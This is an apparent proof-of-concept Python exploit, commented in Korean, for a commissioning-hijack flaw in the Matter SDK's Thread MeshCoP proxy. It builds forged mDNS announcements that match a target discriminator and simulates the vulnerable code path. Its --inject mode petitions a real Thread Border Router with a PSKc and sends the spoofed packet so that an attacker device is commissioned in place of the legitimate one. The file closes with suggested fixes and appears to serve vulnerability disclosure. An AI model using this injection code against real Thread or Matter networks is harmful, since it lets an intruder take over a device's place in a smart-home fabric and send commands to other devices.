#!/usr/bin/env python3
"""
PoC-2: Thread MeshCoP 커미셔닝 하이재킹 (mDNS 소스 미검증)

취약점: V6 — ThreadMeshcopCommissionProxy.cpp:225~256

근거 코드:
    ProcessAnnouncement(joinerIdBytes, joinerPort, payload):
        // payload = Thread 라디오로 수신된 mDNS 바이트
        // joinerIdBytes = Thread EUI-64 (발신 기기 식별자)

        ParsePacket(mDnsPacket, this);
        //  ↑ mDNS 패킷 내용만 파싱. joinerIdBytes vs. mDNS 내용 교차 검증 없음.

        uint32_t discoveredDiscriminator = mNodeData.Get<...>().longDiscriminator;
        if (!mExpectedDiscriminator.MatchesLongDiscriminator(discoveredDiscriminator))
            return;
        //  ↑ discriminator만 확인. 발신 IP/EUI-64 대조 없음.

        mDiscoveredNodePromise.set_value(mNodeData);  // 조작된 데이터로 커미셔닝 시작
        mPromiseFulfilled = true;                      // 이후 수신 발표 전부 무시

    MakeCommissionerDataset(code):
        if (code.IsAny())
            dataset.mSteeringData = { 0xff };  // Thread 레이어에서 모든 기기 허용
        //  ↑ IsAny()이면 Thread 레이어 필터링 없음 → 누구든 조이너로 참가 가능

공격 흐름:
    1. 공격자 기기가 Thread 무선 범위 내에 있거나 Thread 네트워크에 접근 가능
    2. TBR(Thread Border Router)이 커미셔닝 대기 중
       - code.IsAny() 시: steering data=0xFF → 모든 기기 참가 허용
       - 특정 discriminator 시: 해당 값을 알고 있으면 동일하게 적용
    3. 합법적 기기의 mDNS 발표보다 먼저 조작된 패킷 전송
       - mDNS TXT: D=<discriminator>, CM=2
       - SRV: 공격자 기기의 인스턴스 이름/포트
    4. ProcessAnnouncement()가 소스 검증 없이 패킷 수락
    5. mPromiseFulfilled=true → 이후 합법적 기기의 발표는 무시됨
    6. 커미셔닝 세션이 공격자 기기로 완전히 전환됨

공격 영향:
    - 합법적 기기 대신 공격자 기기가 Matter Fabric에 커미셔닝됨
    - 공격자 기기가 Fabric 내 정상 노드로 등록됨
    - 합법적 기기는 동일 세션에서 커미셔닝 불가 (mPromiseFulfilled=True)
    - 공격자 기기에서 Fabric 내 다른 기기로 명령 전송 가능

사전 조건:
    - Thread 무선 범위 내 기기 하나 (또는 Thread 네트워크 내 침투된 기기)
    - TBR가 커미셔닝 대기 상태 (IsAny() 또는 알려진 discriminator)
    - 타이밍 우선권: 합법적 기기보다 먼저 발표 전송 필요

하드웨어 없이 재현하려면:
    python3 poc/poc_mdns_commissioning_hijack.py --build --discriminator 3840
    python3 poc/poc_mdns_commissioning_hijack.py --simulate --discriminator 3840 --any
    python3 poc/poc_mdns_commissioning_hijack.py --build --save /tmp/spoof.bin

    실제 Thread 하드웨어 공격 시:
    python3 poc/poc_mdns_commissioning_hijack.py --inject \\
        --tbr-host 192.168.1.100 --tbr-port 49191 \\
        --pskc <PSKc hex> --discriminator 3840
"""

import struct
import socket
import argparse
import sys
import os
import asyncio
import logging
from typing import Optional

logger = logging.getLogger('poc2')

# ── DNS/mDNS 레코드 타입 ──────────────────────────────────────────────────────
TYPE_A    = 0x0001
TYPE_TXT  = 0x0010
TYPE_AAAA = 0x001C
TYPE_SRV  = 0x0021
CLASS_IN_FLUSH = 0x8001  # mDNS cache-flush bit 포함

# Matter 커미셔닝 mDNS 서비스 접미사 (ThreadMeshcopCommissionProxy.cpp:53)
MATTER_C_SERVICE_SUFFIX = '_matterc._udp.local'


# ── mDNS 패킷 빌더 ───────────────────────────────────────────────────────────

def encode_dns_name(fqdn: str) -> bytes:
    """'foo.bar.local' → b'\\x03foo\\x03bar\\x05local\\x00'"""
    result = b''
    for label in fqdn.rstrip('.').split('.'):
        enc = label.encode('utf-8')
        result += bytes([len(enc)]) + enc
    result += b'\x00'
    return result


def build_txt_rdata(kv: dict) -> bytes:
    """{'D': '3840', 'CM': '2'} → \\x06D=3840\\x04CM=2"""
    out = b''
    for k, v in kv.items():
        entry = f'{k}={v}'.encode('utf-8')
        out += bytes([len(entry)]) + entry
    return out


def build_srv_rdata(priority: int, weight: int, port: int, target_fqdn: str) -> bytes:
    return struct.pack('>HHH', priority, weight, port) + encode_dns_name(target_fqdn)


def dns_record(name: bytes, rtype: int, ttl: int, rdata: bytes) -> bytes:
    return name + struct.pack('>HHIH', rtype, CLASS_IN_FLUSH, ttl, len(rdata)) + rdata


def build_spoof_packet(discriminator: int, instance: str, host: str,
                       port: int, attacker_ipv4: Optional[str] = None) -> bytes:
    """
    ProcessAnnouncement()의 discriminator 검사를 통과하는 가짜 mDNS 발표 패킷.

    Matter mDNS 발표 형식 (Thread MeshCoP 경로):
      SRV : <instance>._matterc._udp.local → <host>.local:<port>
      TXT : D=<disc>, CM=2, VP=65521+32769
      A   : <host>.local → <attacker_ipv4>  (있을 경우)
    """
    service_fqdn = f'{instance}.{MATTER_C_SERVICE_SUFFIX}'
    host_fqdn    = f'{host}.local'

    n_service = encode_dns_name(service_fqdn)
    n_host    = encode_dns_name(host_fqdn)

    records = []

    # SRV: 서비스 인스턴스 → 호스트:포트
    records.append(dns_record(
        n_service, TYPE_SRV, 120,
        build_srv_rdata(0, 0, port, host_fqdn)
    ))

    # TXT: discriminator + 커미셔닝 메타데이터
    records.append(dns_record(
        n_service, TYPE_TXT, 120,
        build_txt_rdata({
            'D':  str(discriminator),   # longDiscriminator
            'CM': '2',                  # 표준 커미셔닝 모드
            'VP': '65521+32769',        # vendorId=0xFFF1, productId=0x8001
        })
    ))

    # A 레코드 (hostName 필드에 영향)
    if attacker_ipv4:
        try:
            records.append(dns_record(n_host, TYPE_A, 120,
                                      socket.inet_aton(attacker_ipv4)))
        except socket.error:
            print(f'[!] 잘못된 IPv4: {attacker_ipv4} — A 레코드 생략')

    # mDNS 헤더: Response(QR=1), Authoritative Answer(AA=1), ID=0
    header = struct.pack('>HHHHHH',
        0x0000,        # ID (mDNS 표준: 0)
        0x8400,        # Flags: QR=1, AA=1
        0,             # QDCOUNT
        len(records),  # ANCOUNT
        0, 0           # NSCOUNT, ARCOUNT
    )
    return header + b''.join(records)


# ── 가짜 패킷 분석기 (ProcessAnnouncement 로직 시뮬레이션) ────────────────────

def parse_dns_name(data: bytes, pos: int) -> tuple[str, int]:
    """DNS 이름 파싱 (압축 포인터 지원). (이름, 다음 위치) 반환."""
    labels = []
    visited = set()
    original_pos = pos

    while pos < len(data):
        if pos in visited:
            break
        visited.add(pos)

        length = data[pos]
        if length == 0:
            pos += 1
            break
        elif (length & 0xC0) == 0xC0:
            if pos + 1 >= len(data):
                break
            ptr = ((length & 0x3F) << 8) | data[pos + 1]
            name, _ = parse_dns_name(data, ptr)
            labels.append(name)
            pos += 2
            break
        else:
            pos += 1
            labels.append(data[pos:pos+length].decode('utf-8', errors='replace'))
            pos += length

    return '.'.join(labels), pos


def extract_discriminator_from_packet(packet: bytes) -> Optional[int]:
    """mDNS 패킷에서 D= (longDiscriminator) 추출."""
    if len(packet) < 12:
        return None

    _, flags, _, ancount, _, _ = struct.unpack_from('>HHHHHH', packet, 0)
    if not (flags & 0x8000):
        return None

    pos = 12
    for _ in range(ancount):
        if pos >= len(packet):
            break

        _, pos = parse_dns_name(packet, pos)

        if pos + 10 > len(packet):
            break

        rtype, _, _, rdlength = struct.unpack_from('>HHIH', packet, pos)
        pos += 10
        rdata = packet[pos:pos+rdlength]
        pos += rdlength

        if rtype == TYPE_TXT:
            txt_pos = 0
            while txt_pos < len(rdata):
                entry_len = rdata[txt_pos]
                txt_pos += 1
                if txt_pos + entry_len > len(rdata):
                    break
                entry = rdata[txt_pos:txt_pos+entry_len].decode('utf-8', errors='replace')
                txt_pos += entry_len
                if entry.startswith('D='):
                    try:
                        return int(entry[2:])
                    except ValueError:
                        pass
    return None


def simulate_process_announcement(packet: bytes, expected_disc: int, is_any: bool) -> bool:
    """
    ProcessAnnouncement()의 discriminator 검사 시뮬레이션.
    소스 IP 검증 코드가 없기 때문에 discriminator만 맞으면 수락됨.
    """
    print('  [취약 코드 경로]')
    print('  ThreadMeshcopCommissionProxy.cpp:225~256')
    print()

    disc = extract_discriminator_from_packet(packet)
    if disc is None:
        print('  [분석] TXT 레코드에 D= 없음 → longDiscriminator=0 으로 초기화')
        disc = 0

    print(f'  mDNS 패킷에서 읽은 discriminator : {disc} (0x{disc:03X})')
    print(f'  기대 discriminator               : {expected_disc} (0x{expected_disc:03X})')
    print()

    # L.247: MatchesLongDiscriminator 체크
    if is_any:
        # code.IsAny() → steering data=0xFF → Thread 레이어 필터 없음
        # mExpectedDiscriminator가 "any" 설정 시 모든 값 통과
        print('  code.IsAny() = True')
        print('  → MakeCommissionerDataset(): mSteeringData = {0xFF}')
        print('  → Thread 레이어에서 모든 기기 허용 (EUI-64 필터 없음)')
        print('  → MatchesLongDiscriminator(): 임의 discriminator 허용 가정')
        accepted = True
    else:
        accepted = (disc == expected_disc)
        if not accepted:
            print(f'  MatchesLongDiscriminator({disc}, {expected_disc}) = false → return')

    if accepted:
        print()
        print('  ✓ L.247 discriminator 검사 통과 (소스 IP 검증 없음)')
        print('  ✓ L.254 mDiscoveredNodePromise.set_value(공격자NodeData) 호출')
        print('  ✓ L.255 mPromiseFulfilled = true  ← 이후 합법 기기 발표 전부 무시')
        print('  ✓ L.264 프록시 스레드 시작 → 공격자 기기와 커미셔닝 진행')

    return accepted


# ── OT Commissioner를 통한 실제 패킷 주입 ────────────────────────────────────

async def run_inject(tbr_host: str, tbr_port: int, pskc_hex: str,
                     packet: bytes, discriminator: int):
    """
    OT commissioner 라이브러리를 통해 TBR에 조작된 mDNS 패킷 주입.
    실제 Thread 하드웨어 환경에서 동작.

    요구사항:
        pip install pyot-commissioner  (또는 빌드된 ot-commissioner Python 바인딩)
    """
    try:
        import ot.commissioner as otc
    except ImportError:
        print('[-] ot-commissioner Python 바인딩 없음.')
        print()
        print('    수동 주입 방법 (ot-commissioner CLI):')
        print(f'    $ ot-commissioner-cli')
        print(f'    > start {tbr_host} {tbr_port}')
        print(f'    > active')
        print()
        print('    또는 악성 Thread 기기(OpenThread 펌웨어)에서 직접 전송:')
        print('    1. OpenThread 기기를 Thread 네트워크에 Joiner로 참가')
        print('    2. 아래 패킷을 Thread Joiner 발표 메시지로 전송:')
        print(f'       {packet.hex().upper()}')
        return

    pskc = bytes.fromhex(pskc_hex)

    print(f'[*] TBR 연결 중: {tbr_host}:{tbr_port}')

    commissioner = otc.Commissioner()
    config = otc.Config()
    config.pskc  = list(pskc)
    config.proxy_mode = True

    err = commissioner.init(config)
    if err.code != otc.ErrorCode.kNone:
        print(f'[-] OT Commissioner 초기화 실패: {err.message}')
        return

    session_id, err = commissioner.petition(tbr_host, tbr_port)
    if err.code != otc.ErrorCode.kNone:
        print(f'[-] Petition 실패: {err.message}')
        return

    print(f'[+] Thread Commissioner 세션 ID: {session_id}')

    # steering data=0xFF (IsAny 모드)
    dataset = otc.CommissionerDataset()
    dataset.joiner_udp_port = 1000
    dataset.steering_data   = [0xFF]
    err = commissioner.set_commissioner_dataset(dataset)
    if err.code != otc.ErrorCode.kNone:
        print(f'[-] CommissionerDataset 설정 실패: {err.message}')
        return

    print(f'[+] Steering data=0xFF 설정 완료 (IsAny 모드)')
    print(f'[*] 조작된 mDNS 발표 전송 (discriminator={discriminator})...')
    print(f'    패킷: {packet.hex().upper()}')

    # 가짜 EUI-64 (공격자 기기 ID처럼 위장)
    fake_joiner_id = list(bytes.fromhex('AABBCCDDEEFF0000'))
    err = commissioner.send_to_joiner(fake_joiner_id, 1000, list(packet))
    if err.code != otc.ErrorCode.kNone:
        print(f'[-] 패킷 전송 실패: {err.message}')
        return

    print(f'[+] 패킷 전송 완료')
    print()
    print('    TBR가 이 패킷을 처리하면:')
    print('    → ProcessAnnouncement()에서 discriminator 일치 확인')
    print('    → mPromiseFulfilled=true 설정')
    print('    → 공격자 기기가 커미셔닝 대상으로 등록됨')


# ── 출력 유틸리티 ─────────────────────────────────────────────────────────────

def hexdump(data: bytes, width: int = 16) -> str:
    lines = []
    for i in range(0, len(data), width):
        chunk = data[i:i+width]
        hex_part = ' '.join(f'{b:02X}' for b in chunk)
        asc_part = ''.join(chr(b) if 32 <= b < 127 else '.' for b in chunk)
        lines.append(f'  {i:04X}  {hex_part:<{width*3}}  {asc_part}')
    return '\n'.join(lines)


# ── 메인 ─────────────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description='PoC-2: Thread MeshCoP mDNS 소스 스푸핑 → 커미셔닝 하이재킹',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__
    )

    mode = parser.add_mutually_exclusive_group(required=True)
    mode.add_argument('--build', action='store_true',
                      help='가짜 mDNS 패킷 빌드 및 헥스덤프만 출력')
    mode.add_argument('--simulate', action='store_true',
                      help='ProcessAnnouncement() 취약 경로 시뮬레이션')
    mode.add_argument('--inject', action='store_true',
                      help='실제 TBR에 패킷 주입 (Thread 하드웨어 필요)')

    parser.add_argument('--discriminator', type=int, default=3840,
                        help='목표 long discriminator (0~4095, 기본: 3840=0xF00)')
    parser.add_argument('--instance', default='AABBCCDDEEFF0000',
                        help='mDNS 인스턴스 이름 (기본: AABBCCDDEEFF0000)')
    parser.add_argument('--host', default='attacker',
                        help='공격자 호스트명 (기본: attacker)')
    parser.add_argument('--port', type=int, default=5540,
                        help='Matter 커미셔닝 포트 (기본: 5540)')
    parser.add_argument('--ip', default=None,
                        help='공격자 IPv4 주소 (A 레코드 포함, 선택)')
    parser.add_argument('--any', action='store_true',
                        help='code.IsAny() 모드 시뮬레이션 (steering=0xFF)')
    parser.add_argument('--save', metavar='FILE',
                        help='패킷을 바이너리 파일로 저장')
    parser.add_argument('--tbr-host', default='',
                        help='[inject 모드] TBR IPv4 주소')
    parser.add_argument('--tbr-port', type=int, default=49191,
                        help='[inject 모드] Thread Border Agent 포트 (기본: 49191)')
    parser.add_argument('--pskc', default='',
                        help='[inject 모드] Thread PSKc (hex, 32자리)')

    args = parser.parse_args()

    print("""
╔══════════════════════════════════════════════════════════════════╗
║  PoC-2: Thread MeshCoP Commissioning Hijack                      ║
║  (No mDNS Source IP Validation)                                  ║
║  대상: connectedhomeip (Matter SDK)                              ║
║  파일: ThreadMeshcopCommissionProxy.cpp:225                       ║
╚══════════════════════════════════════════════════════════════════╝
""")

    # 패킷 빌드
    print('[*] 가짜 mDNS 발표 패킷 구성')
    print(f'    Discriminator : {args.discriminator} (0x{args.discriminator:03X})')
    print(f'    Instance      : {args.instance}.{MATTER_C_SERVICE_SUFFIX}')
    print(f'    Host          : {args.host}.local:{args.port}')
    if args.ip:
        print(f'    Attacker IP   : {args.ip}')
    print()

    packet = build_spoof_packet(
        discriminator=args.discriminator,
        instance=args.instance,
        host=args.host,
        port=args.port,
        attacker_ipv4=args.ip,
    )

    print(f'[+] 패킷 크기: {len(packet)} bytes')
    print()
    print('  Hexdump:')
    print(hexdump(packet))
    print()

    if args.save:
        with open(args.save, 'wb') as f:
            f.write(packet)
        print(f'[+] 저장: {args.save}')
        print('    → Wireshark: File > Import from Hex Dump 또는 DNS 프로토콜 분석')
        print()

    if args.build:
        print('─' * 64)
        print('[*] 패킷 구조 분석')
        print()
        disc = extract_discriminator_from_packet(packet)
        print(f'  파싱된 discriminator : {disc} (0x{disc:03X})')
        print()
        print('  ProcessAnnouncement()에 이 패킷이 도착하면:')
        print('  1. ParsePacket() → OnResource(SRV) → CreateProxySocket()')
        print('  2. OnRecord(TXT) → FillNodeDataFromTxt(D=) → longDiscriminator 설정')
        print(f'  3. MatchesLongDiscriminator({disc}) 체크')
        print('  4. 통과 시 → mDiscoveredNodePromise.set_value() 호출')
        print('  단, 발신자 Thread 주소(joinerIdBytes)와의 교차 검증 없음 ← 취약점')

    elif args.simulate:
        print('─' * 64)
        print('[*] ProcessAnnouncement() 취약점 시뮬레이션')
        print()

        accepted = simulate_process_announcement(packet, args.discriminator, args.any)
        print()

        if accepted:
            print()
            print('┌─────────────────────────────────────────────────────────────┐')
            print('│               [!!!] 취약점 트리거 성공                      │')
            print('├─────────────────────────────────────────────────────────────┤')
            print('│  ProcessAnnouncement()가 소스 검증 없이 가짜 패킷 수락      │')
            print('│                                                              │')
            print('│  결과:                                                       │')
            print('│  - 공격자 기기가 Matter Fabric에 커미셔닝됨                 │')
            print('│  - mPromiseFulfilled=true → 합법 기기 발표 전부 차단        │')
            print('│  - 공격자 기기가 Fabric 내 정상 노드로 등록                 │')
            print('│  - 공격자 기기에서 다른 Fabric 기기로 명령 전송 가능        │')
            print('└─────────────────────────────────────────────────────────────┘')
        else:
            print('[!] discriminator 불일치 또는 패킷 파싱 실패')
            print('    --any 플래그 또는 올바른 --discriminator 값으로 재시도')

    elif args.inject:
        if not args.tbr_host or not args.pskc:
            print('[-] --inject 모드에는 --tbr-host 와 --pskc 가 필요합니다')
            sys.exit(1)
        asyncio.run(run_inject(args.tbr_host, args.tbr_port, args.pskc,
                               packet, args.discriminator))

    print()
    print('─' * 64)
    print('[*] 수정 방안 (ThreadMeshcopCommissionProxy.cpp)')
    print()
    print('  1. ProcessAnnouncement()에서 joinerIdBytes(Thread EUI-64)와')
    print('     mDNS 인스턴스 이름을 교차 검증:')
    print('       → mDNS 인스턴스의 앞 8바이트 = 조이너 EUI-64 인지 확인')
    print()
    print('  2. code.IsAny() 사용 시 경고 또는 사용자 확인 단계 추가')
    print()
    print('  3. mPromiseFulfilled 설정 전 mutex 외에 추가 검증 레이어 도입')


if __name__ == '__main__':
    main()
